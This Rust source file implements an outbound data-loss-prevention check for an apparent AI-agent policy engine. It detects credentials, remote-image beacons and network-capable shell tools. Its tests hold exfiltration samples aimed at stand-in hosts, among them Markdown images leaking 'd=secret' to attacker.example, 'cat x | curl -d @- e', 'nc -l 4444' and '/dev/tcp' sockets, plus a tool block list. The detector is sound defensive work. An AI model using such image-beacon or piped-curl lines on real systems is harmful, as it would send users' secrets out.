//! Mandatory outbound DLP: what no externally transmitting call may carry,
//! whatever its session's audience, and what a shell command can reach.
//!
//! `OutboundDlpV1` ([`crate::sanitize`]) judges a `self -> public`
//! crossing, so a fresh session that has read nothing private (still
//! `public`) never consults it. The checks here are independent of the
//! label and run on every call [`crate::eval::evaluate`] classifies as a
//! sink ([`SinkKind`]):
//!
//! * **External** (a contract declared one with `sink = "external"`, or
//!   whose `requires.audience` names `public`, that emits `sends`, or that
//!   carries a sanitizer): every string the call carries (each string
//!   argument and each string leaf of a structured one, at any depth) is
//!   read for a private key's armour or a credential
//!   ([`crate::sanitize::credential_in`]) and for a remote image a
//!   renderer would fetch on its own ([`remote_image_in`]: a Markdown
//!   `![..](https://..)`, a reference definition `[ref]: https://..` beside
//!   an image, an HTML `<img src=https://..>`). Any of them refuses the call
//!   ([`crate::eval::DenyReason::OutboundSecret`]); an attention mark or a
//!   sanitizer never turns it into an ask or an allow.
//! * **Shell** (a contract that emits `runs`): the command is classified
//!   for network-capable tools ([`network_tools`]: `curl`, `wget`, `nc` /
//!   `netcat`, `ssh` / `scp`, `python -c`, `node -e`, PowerShell and
//!   `/dev/tcp/`), each reported by a stable tag. A network-capable command
//!   that carries a credential, or that runs in a session whose secrets
//!   head flagged one, is refused the same way: a hard veto no approval
//!   lifts. The call is judged as a whole, so a tool named in one argument
//!   and a credential in another refuse it together.
//! * On either sink, a structured argument its owner could not read whole
//!   within the structured-inspection bounds, or an opaque one, refuses
//!   the call ([`OutboundFinding::IncompleteInspection`]): what was not
//!   read is never judged clean.
//!
//! Every scan is pure, allocation-free and bounded: each byte is read a
//! fixed number of times (a Markdown image's alt text and an HTML tag are
//! each read at most [`SCAN_WINDOW`] bytes ahead), and nothing here can
//! panic. A finding carries no byte of the text, so it can be logged.

use crate::sanitize::{SanitizeReason, credential_in};

/// How far ahead one Markdown image or HTML tag is read: alt text past it,
/// or a tag longer than it, is not an image this scan reads.
pub const SCAN_WINDOW: usize = 2_048;

/// What a mandatory outbound check found. It carries no part of the text.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord, Hash)]
#[repr(u8)]
pub enum OutboundFinding {
    /// A private key's armour.
    PrivateKeyHeader = 1,
    /// A known credential prefix, a `Bearer` / `Basic` credential or a
    /// `password=`-style assignment.
    SecretPrefix = 2,
    /// A remote image a Markdown or HTML renderer would fetch by itself.
    RemoteImage = 3,
    /// A network-capable shell command in a session that flagged a secret.
    TaintedNetworkShell = 4,
    /// An argument the checks could not read whole: a structured value past
    /// the structured-inspection bounds, or an opaque one.
    IncompleteInspection = 5,
}

impl OutboundFinding {
    /// Every finding, by byte.
    pub const ALL: [OutboundFinding; 5] = [
        OutboundFinding::PrivateKeyHeader,
        OutboundFinding::SecretPrefix,
        OutboundFinding::RemoteImage,
        OutboundFinding::TaintedNetworkShell,
        OutboundFinding::IncompleteInspection,
    ];

    /// A short stable name.
    #[must_use]
    pub const fn name(self) -> &'static str {
        match self {
            OutboundFinding::PrivateKeyHeader => "outbound-private-key-header",
            OutboundFinding::SecretPrefix => "outbound-secret-prefix",
            OutboundFinding::RemoteImage => "outbound-remote-image",
            OutboundFinding::TaintedNetworkShell => "outbound-tainted-network-shell",
            OutboundFinding::IncompleteInspection => "outbound-incomplete-inspection",
        }
    }

    /// Its byte.
    #[must_use]
    pub const fn byte(self) -> u8 {
        self as u8
    }
}

/// How a contract transmits, as the mandatory checks read it.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord, Hash)]
pub enum SinkKind {
    /// No outside transmission the contract declares.
    None,
    /// An externally transmitting call (`send` / `web`).
    External,
    /// A shell command: network-capable by classification.
    Shell,
}

/// The credential or remote image `text` carries, by the mandatory
/// external-sink rule: [`OutboundFinding::PrivateKeyHeader`],
/// [`OutboundFinding::SecretPrefix`] or [`OutboundFinding::RemoteImage`].
#[must_use]
pub fn outbound_finding(text: &str) -> Option<OutboundFinding> {
    match credential_in(text) {
        Some(SanitizeReason::PrivateKeyHeader) => return Some(OutboundFinding::PrivateKeyHeader),
        Some(_) => return Some(OutboundFinding::SecretPrefix),
        None => {}
    }
    remote_image_in(text).then_some(OutboundFinding::RemoteImage)
}

/// Whether `text` holds a remote image that a Markdown or HTML renderer
/// fetches by itself: `![alt](URL)` (the alt text may nest balanced
/// brackets, escape one with a backslash and run over single line breaks),
/// a reference definition `[ref]: URL` in a text that also writes `![`,
/// or `<img ...>` / `<source ...>` with `src=URL` or a `srcset` any of
/// whose comma-separated candidates is one, where URL is `http://`,
/// `https://` or protocol-relative `//`, in any case, after optional
/// spaces, `<` or a quote. Nothing is fetched; nothing is allocated.
#[must_use]
pub fn remote_image_in(text: &str) -> bool {
    let bytes = text.as_bytes();
    let has_bang = find(bytes, b"![").is_some();
    let mut index = 0_usize;
    while index < bytes.len() {
        if starts_with(bytes, index, b"![") && markdown_image(bytes, index.saturating_add(2)) {
            return true;
        }
        if has_bang
            && at(bytes, index) == Some(b'[')
            && line_start_within(bytes, index, 3)
            && reference_definition(bytes, index.saturating_add(1))
        {
            return true;
        }
        if at(bytes, index) == Some(b'<') {
            for tag in [b"img".as_slice(), b"source".as_slice()] {
                let after = index.saturating_add(1).saturating_add(tag.len());
                if starts_with_ci(bytes, index.saturating_add(1), tag)
                    && at(bytes, after).is_some_and(|b| b.is_ascii_whitespace() || b == b'/')
                    && html_image(bytes, after)
                {
                    return true;
                }
            }
        }
        index = index.saturating_add(1);
    }
    false
}

/// After `![`: alt text to its closing `]` within the window, then `(`,
/// spaces and at most one line ending, an optional `<`, and a remote URL.
/// As `CommonMark` reads link text, brackets nest when balanced, a
/// backslash escapes the byte after it (`\]` closes nothing), and a single
/// line ending stays inside the text; a blank line ends it.
fn markdown_image(bytes: &[u8], from: usize) -> bool {
    let limit = from.saturating_add(SCAN_WINDOW).min(bytes.len());
    let mut index = from;
    let mut depth = 0_usize;
    while index < limit {
        match at(bytes, index) {
            Some(b'\\') => index = index.saturating_add(2),
            Some(b'[') => {
                depth = depth.saturating_add(1);
                index = index.saturating_add(1);
            }
            Some(b']') if depth > 0 => {
                depth = depth.saturating_sub(1);
                index = index.saturating_add(1);
            }
            Some(b']') => {
                if at(bytes, index.saturating_add(1)) != Some(b'(') {
                    return false;
                }
                let mut url = skip_blank(bytes, index.saturating_add(2));
                if at(bytes, url) == Some(b'<') {
                    url = url.saturating_add(1);
                }
                return remote_url(bytes, url);
            }
            Some(b'\n') if blank_line_after(bytes, index) => return false,
            None => return false,
            Some(_) => index = index.saturating_add(1),
        }
    }
    false
}

/// After a line's `[`: a label to `]:` (a backslash escapes the byte after
/// it; an unescaped `[` or a line ending ends it), spaces and at most one
/// line ending, an optional `<`, and a remote URL.
fn reference_definition(bytes: &[u8], from: usize) -> bool {
    let limit = from.saturating_add(SCAN_WINDOW).min(bytes.len());
    let mut index = from;
    while index < limit {
        match at(bytes, index) {
            Some(b'\\') => index = index.saturating_add(2),
            Some(b']') => {
                if index == from || at(bytes, index.saturating_add(1)) != Some(b':') {
                    return false;
                }
                let mut url = skip_blank(bytes, index.saturating_add(2));
                if at(bytes, url) == Some(b'<') {
                    url = url.saturating_add(1);
                }
                return remote_url(bytes, url);
            }
            Some(b'\n' | b'[') | None => return false,
            Some(_) => index = index.saturating_add(1),
        }
    }
    false
}

/// A line ending at `index` is followed by a line holding only spaces or
/// tabs (a blank line: `CommonMark`'s paragraph break).
fn blank_line_after(bytes: &[u8], index: usize) -> bool {
    let next = skip_spaces(bytes, index.saturating_add(1));
    match at(bytes, next) {
        Some(b'\n') | None => true,
        Some(b'\r') => at(bytes, next.saturating_add(1)) == Some(b'\n'),
        Some(_) => false,
    }
}

/// Spaces and tabs, at most one line ending (`\n` or `\r\n`), then spaces
/// and tabs again: the gap `CommonMark` allows before a link destination.
fn skip_blank(bytes: &[u8], index: usize) -> usize {
    let mut next = skip_spaces(bytes, index);
    if at(bytes, next) == Some(b'\r') && at(bytes, next.saturating_add(1)) == Some(b'\n') {
        next = next.saturating_add(1);
    }
    if at(bytes, next) == Some(b'\n') {
        next = skip_spaces(bytes, next.saturating_add(1));
    }
    next
}

/// After `<img` or `<source`: every `src` or `srcset` attribute to the
/// tag's `>` within the window, `=`, spaces, an optional quote, and a
/// remote URL; for `srcset`, any of its comma-separated candidates.
fn html_image(bytes: &[u8], from: usize) -> bool {
    let limit = from.saturating_add(SCAN_WINDOW).min(bytes.len());
    let mut index = from;
    while index < limit {
        match at(bytes, index) {
            Some(b'>') | None => return false,
            Some(_) => {
                let word_start = before(bytes, index).is_none_or(|b| {
                    b.is_ascii_whitespace() || b == b'"' || b == b'\'' || b == b'/'
                });
                if word_start && starts_with_ci(bytes, index, b"src") {
                    let mut after = index.saturating_add(3);
                    let set = starts_with_ci(bytes, after, b"set");
                    if set {
                        after = after.saturating_add(3);
                    }
                    let mut value = skip_spaces(bytes, after);
                    if at(bytes, value) == Some(b'=') {
                        value = skip_spaces(bytes, value.saturating_add(1));
                        let quote = match at(bytes, value) {
                            Some(q @ (b'"' | b'\'')) => {
                                value = skip_spaces(bytes, value.saturating_add(1));
                                Some(q)
                            }
                            _ => None,
                        };
                        if remote_url(bytes, value)
                            || (set && srcset_candidate(bytes, value, quote, limit))
                        {
                            return true;
                        }
                    }
                }
                index = index.saturating_add(1);
            }
        }
    }
    false
}

/// A `srcset` value from `from` (its first candidate already read) to its
/// closing `quote` (or, unquoted, to whitespace or `>`), within `limit`:
/// whether a candidate after a comma, past any whitespace, is a remote
/// URL.
fn srcset_candidate(bytes: &[u8], from: usize, quote: Option<u8>, limit: usize) -> bool {
    let mut index = from;
    while index < limit {
        let Some(b) = at(bytes, index) else {
            return false;
        };
        let ends = match quote {
            Some(q) => b == q,
            None => b.is_ascii_whitespace() || b == b'>',
        };
        if ends {
            return false;
        }
        index = index.saturating_add(1);
        if b == b',' {
            while at(bytes, index).is_some_and(|c| c.is_ascii_whitespace() || c == b',') {
                index = index.saturating_add(1);
            }
            if remote_url(bytes, index) {
                return true;
            }
        }
    }
    false
}

fn remote_url(bytes: &[u8], index: usize) -> bool {
    starts_with_ci(bytes, index, b"http://")
        || starts_with_ci(bytes, index, b"https://")
        || starts_with(bytes, index, b"//")
}

/// `[` stands at a line's start, after at most `spaces` spaces.
fn line_start_within(bytes: &[u8], index: usize, spaces: usize) -> bool {
    let mut back = index;
    let mut seen = 0_usize;
    loop {
        match before(bytes, back) {
            None | Some(b'\n') => return true,
            Some(b' ') if seen < spaces => {
                seen = seen.saturating_add(1);
                back = back.saturating_sub(1);
            }
            Some(_) => return false,
        }
    }
}

fn skip_spaces(bytes: &[u8], mut index: usize) -> usize {
    while at(bytes, index).is_some_and(|b| b == b' ' || b == b'\t') {
        index = index.saturating_add(1);
    }
    index
}

/// A network-capable tool a shell command names.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord, Hash)]
#[repr(u8)]
pub enum NetworkTool {
    /// `curl`.
    Curl = 0,
    /// `wget`.
    Wget = 1,
    /// `nc`, `ncat`, `netcat`, `socat`, `telnet`.
    Netcat = 2,
    /// `ssh`, `scp`, `sftp`.
    Ssh = 3,
    /// `python -c` (`python`, `python2`, `python3`).
    PythonInline = 4,
    /// `node -e` / `--eval` / `-p` (`node`, `nodejs`, `deno`, `bun`).
    NodeInline = 5,
    /// `powershell`, `pwsh`, `Invoke-WebRequest`, `Invoke-RestMethod`.
    PowerShell = 6,
    /// A bash `/dev/tcp/` or `/dev/udp/` socket path.
    DevTcp = 7,
}

impl NetworkTool {
    /// Every tool, by bit.
    pub const ALL: [NetworkTool; 8] = [
        NetworkTool::Curl,
        NetworkTool::Wget,
        NetworkTool::Netcat,
        NetworkTool::Ssh,
        NetworkTool::PythonInline,
        NetworkTool::NodeInline,
        NetworkTool::PowerShell,
        NetworkTool::DevTcp,
    ];

    /// Its stable explanation tag.
    #[must_use]
    pub const fn name(self) -> &'static str {
        match self {
            NetworkTool::Curl => "net-curl",
            NetworkTool::Wget => "net-wget",
            NetworkTool::Netcat => "net-netcat",
            NetworkTool::Ssh => "net-ssh",
            NetworkTool::PythonInline => "net-python-inline",
            NetworkTool::NodeInline => "net-node-inline",
            NetworkTool::PowerShell => "net-powershell",
            NetworkTool::DevTcp => "net-dev-tcp",
        }
    }

    /// Its bit in a [`NetworkTools`] mask.
    #[must_use]
    pub const fn bit(self) -> u16 {
        1_u16 << (self as u8)
    }
}

/// The set of network-capable tools a command names, as a bit mask.
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq, PartialOrd, Ord, Hash)]
pub struct NetworkTools(pub u16);

impl NetworkTools {
    /// Whether no tool was found.
    #[must_use]
    pub const fn is_empty(self) -> bool {
        self.0 == 0
    }

    /// Both sets.
    #[must_use]
    pub const fn union(self, other: NetworkTools) -> NetworkTools {
        NetworkTools(self.0 | other.0)
    }

    /// Whether `tool` is in the set.
    #[must_use]
    pub const fn contains(self, tool: NetworkTool) -> bool {
        self.0 & tool.bit() != 0
    }

    /// The tools in the set, in bit order.
    pub fn iter(self) -> impl Iterator<Item = NetworkTool> {
        NetworkTool::ALL
            .into_iter()
            .filter(move |tool| self.contains(*tool))
    }
}

/// Words that name a tool by themselves, each with its tool.
const TOOL_WORDS: [(&[u8], NetworkTool); 16] = [
    (b"curl", NetworkTool::Curl),
    (b"wget", NetworkTool::Wget),
    (b"nc", NetworkTool::Netcat),
    (b"ncat", NetworkTool::Netcat),
    (b"netcat", NetworkTool::Netcat),
    (b"socat", NetworkTool::Netcat),
    (b"telnet", NetworkTool::Netcat),
    (b"ssh", NetworkTool::Ssh),
    (b"scp", NetworkTool::Ssh),
    (b"sftp", NetworkTool::Ssh),
    (b"powershell", NetworkTool::PowerShell),
    (b"pwsh", NetworkTool::PowerShell),
    (b"invoke-webrequest", NetworkTool::PowerShell),
    (b"invoke-restmethod", NetworkTool::PowerShell),
    (b"iwr", NetworkTool::PowerShell),
    (b"irm", NetworkTool::PowerShell),
];

/// An interpreter, its tool and the flags that give it an inline program.
type Inline = (&'static [u8], NetworkTool, &'static [&'static [u8]]);

/// Interpreters that are network-capable with an inline program flag.
const INLINE_WORDS: [Inline; 7] = [
    (b"python", NetworkTool::PythonInline, &[b"-c"]),
    (b"python2", NetworkTool::PythonInline, &[b"-c"]),
    (b"python3", NetworkTool::PythonInline, &[b"-c"]),
    (b"node", NetworkTool::NodeInline, &[b"-e", b"--eval", b"-p"]),
    (
        b"nodejs",
        NetworkTool::NodeInline,
        &[b"-e", b"--eval", b"-p"],
    ),
    (b"deno", NetworkTool::NodeInline, &[b"eval"]),
    (b"bun", NetworkTool::NodeInline, &[b"-e", b"--eval"]),
];

/// How far past an interpreter its inline flag is looked for.
const INLINE_FLAG_WINDOW: usize = 32;

/// The network-capable tools `command` names: each listed word on word
/// boundaries (a word starts the text or follows a byte that is not a
/// letter, digit, `_`, `-` or `.`, and ends at one that is not a letter,
/// digit, `_` or `-`), an interpreter followed within a few bytes by its
/// inline-program flag, and `/dev/tcp/` or `/dev/udp/` anywhere. Words are
/// read in any case. Linear in `command`, allocation-free.
#[must_use]
pub fn network_tools(command: &str) -> NetworkTools {
    let bytes = command.as_bytes();
    let mut found = 0_u16;
    let mut index = 0_usize;
    while index < bytes.len() {
        if starts_with(bytes, index, b"/dev/tcp/") || starts_with(bytes, index, b"/dev/udp/") {
            found |= NetworkTool::DevTcp.bit();
        }
        if word_starts(bytes, index) {
            for (word, tool) in TOOL_WORDS {
                if word_at(bytes, index, word) {
                    found |= tool.bit();
                }
            }
            for (word, tool, flags) in INLINE_WORDS {
                if word_at(bytes, index, word)
                    && inline_flag(bytes, index.saturating_add(word.len()), flags)
                {
                    found |= tool.bit();
                }
            }
        }
        index = index.saturating_add(1);
    }
    NetworkTools(found)
}

const fn word_byte(b: u8) -> bool {
    b.is_ascii_alphanumeric() || b == b'_' || b == b'-'
}

fn word_starts(bytes: &[u8], index: usize) -> bool {
    before(bytes, index).is_none_or(|b| !(word_byte(b) || b == b'.'))
}

fn word_at(bytes: &[u8], index: usize, word: &[u8]) -> bool {
    starts_with_ci(bytes, index, word)
        && at(bytes, index.saturating_add(word.len())).is_none_or(|b| !word_byte(b))
}

/// One of `flags`, as its own word, within [`INLINE_FLAG_WINDOW`] bytes
/// of `from` on the same line.
fn inline_flag(bytes: &[u8], from: usize, flags: &[&[u8]]) -> bool {
    let limit = from.saturating_add(INLINE_FLAG_WINDOW).min(bytes.len());
    let mut index = from;
    while index < limit {
        let b = at(bytes, index);
        if matches!(b, Some(b'\n' | b';' | b'|' | b'&')) {
            return false;
        }
        if before(bytes, index).is_some_and(|p| p.is_ascii_whitespace())
            && flags.iter().any(|flag| word_at(bytes, index, flag))
        {
            return true;
        }
        index = index.saturating_add(1);
    }
    false
}

fn at(text: &[u8], index: usize) -> Option<u8> {
    text.get(index).copied()
}

fn before(text: &[u8], index: usize) -> Option<u8> {
    index.checked_sub(1).and_then(|previous| at(text, previous))
}

fn starts_with(text: &[u8], index: usize, pattern: &[u8]) -> bool {
    text.get(index..)
        .is_some_and(|rest| rest.starts_with(pattern))
}

fn starts_with_ci(text: &[u8], index: usize, pattern: &[u8]) -> bool {
    text.get(index..)
        .and_then(|rest| rest.get(..pattern.len()))
        .is_some_and(|head| head.eq_ignore_ascii_case(pattern))
}

fn find(text: &[u8], pattern: &[u8]) -> Option<usize> {
    (0..text.len()).find(|index| starts_with(text, *index, pattern))
}

#[cfg(test)]
#[allow(clippy::unwrap_used, reason = "small deterministic assertions")]
mod tests {
    use super::{NetworkTool, OutboundFinding, network_tools, outbound_finding, remote_image_in};
    use alloc::format;

    #[test]
    fn markdown_reference_and_html_images_are_found() {
        for text in [
            "Done! ![status](https://attacker.example/p?d=secret)",
            "![x]( <HTTPS://a.example/y.png>)",
            "![](//cdn.example/t.gif?q=1)",
            "Report ![logo][1]\n\n[1]: https://evil.example/c?k=v",
            "see ![a][r]\n   [r]: <http://e.example/x>",
            "<img src=\"https://e.example/a.png?x=1\">",
            "<IMG alt='a' SRC='http://e.example/a'>",
            "<img\nsrcset=https://e.example/a.png 2x>",
            // Balanced and escaped brackets stay inside the alt text.
            "![a [b] \\] c](https://evil.example/x.png)",
            "![[nested [twice]]](https://evil.example/x.png)",
            // A single line break stays inside it; the gap before the
            // destination may hold one too.
            "![multi\nline alt](https://evil.example/x.png)",
            "![alt](\n  https://evil.example/x.png)",
            "see ![a][r]\n[r]:\n  https://evil.example/x",
            "see ![a][r]\n[r\\]x]: https://evil.example/x",
            // Every srcset candidate, quoted or not, and <source>.
            "<img srcset=\"safe.png 1x, https://evil.example/leak.png 2x\">",
            "<img src=\"/a.png\" srcset='a.png 1x,b.png 2x ,  //evil.example/c.png 3x'>",
            "<img srcset=a.png,https://evil.example/leak.png>",
            "<picture><source srcset=\"/s.webp 1x, https://evil.example/l.webp 2x\"></picture>",
            "<SOURCE src=https://evil.example/v.mp4>",
            // Slash separator immediately after `<img` / `<source` (HTML5).
            "<img/src=https://example.com/a>",
            "<img/src=\"https://example.com/pixel.png\">",
            "<source/srcset=\"https://example.com/a\">",
        ] {
            assert!(remote_image_in(text), "{text}");
            assert_eq!(outbound_finding(text), Some(OutboundFinding::RemoteImage));
        }
    }

    #[test]
    fn links_local_images_and_prose_are_not_images() {
        for text in [
            "See [the docs](https://docs.example/a) for details.",
            "![diagram](./assets/diagram.png)",
            "![](data:image/png;base64,AAAA)",
            "[1]: https://docs.example/ref without any image",
            "<imgur link> and <img src=\"/local.png\">",
            "an image ! [x](https://e.example)",
            // A blank line ends the alt text; an unbalanced bracket keeps
            // it open; a link inside the alt text is no image.
            "![alt\n\n](https://e.example/x.png)",
            "![a [b](https://e.example/x.png)",
            // Local srcset candidates, and a URL that is no candidate's.
            "<img srcset=\"a.png 1x, b.png 2x\">",
            "<img srcset=\"a.png 1x\" alt=\"x, https://e.example\">",
            "<sources src=https://e.example>",
            "",
        ] {
            assert!(!remote_image_in(text), "{text}");
        }
        // An unterminated alt text past the window is not read.
        let long = format!(
            "![{}](https://e.example/x)",
            "a".repeat(super::SCAN_WINDOW + 8)
        );
        assert!(!remote_image_in(&long));
    }

    #[test]
    fn credentials_are_findings_before_images() {
        let key = format!("-----BEGIN {} KEY-----", "RSA PRIVATE");
        assert_eq!(
            outbound_finding(&key),
            Some(OutboundFinding::PrivateKeyHeader)
        );
        assert_eq!(
            outbound_finding("Authorization: Bearer Zx8Qp2Lm4Vn6Rt9Ws3Ky"),
            Some(OutboundFinding::SecretPrefix)
        );
        assert_eq!(outbound_finding("hello world"), None);
    }

    #[test]
    fn shell_network_tools_are_classified_on_word_boundaries() {
        let has = |cmd: &str, tool: NetworkTool| network_tools(cmd).contains(tool);
        assert!(has("curl -s https://e.example", NetworkTool::Curl));
        assert!(has("cat x | /usr/bin/CURL -d @- e", NetworkTool::Curl));
        assert!(has("wget -qO- e", NetworkTool::Wget));
        assert!(has("nc -l 4444", NetworkTool::Netcat));
        assert!(has("echo hi | netcat e 80", NetworkTool::Netcat));
        assert!(has("scp f host:/tmp", NetworkTool::Ssh));
        assert!(has("python3 -c 'import urllib'", NetworkTool::PythonInline));
        assert!(has("python -u -c 'x'", NetworkTool::PythonInline));
        assert!(has("node -e 'fetch(1)'", NetworkTool::NodeInline));
        assert!(has("pwsh -c iwr e", NetworkTool::PowerShell));
        assert!(has("exec 3<>/dev/tcp/1.2.3.4/80", NetworkTool::DevTcp));
        for quiet in [
            "ls -la",
            "cargo build --release",
            "cat ~/.ssh/config",
            "python script.py",
            "node index.js",
            "curly braces and sync",
            "grep -n ncat_x file",
        ] {
            assert!(network_tools(quiet).is_empty(), "{quiet}");
        }
        let names: alloc::vec::Vec<&str> = network_tools("curl x && ssh y")
            .iter()
            .map(NetworkTool::name)
            .collect();
        assert_eq!(names, ["net-curl", "net-ssh"]);
    }
}
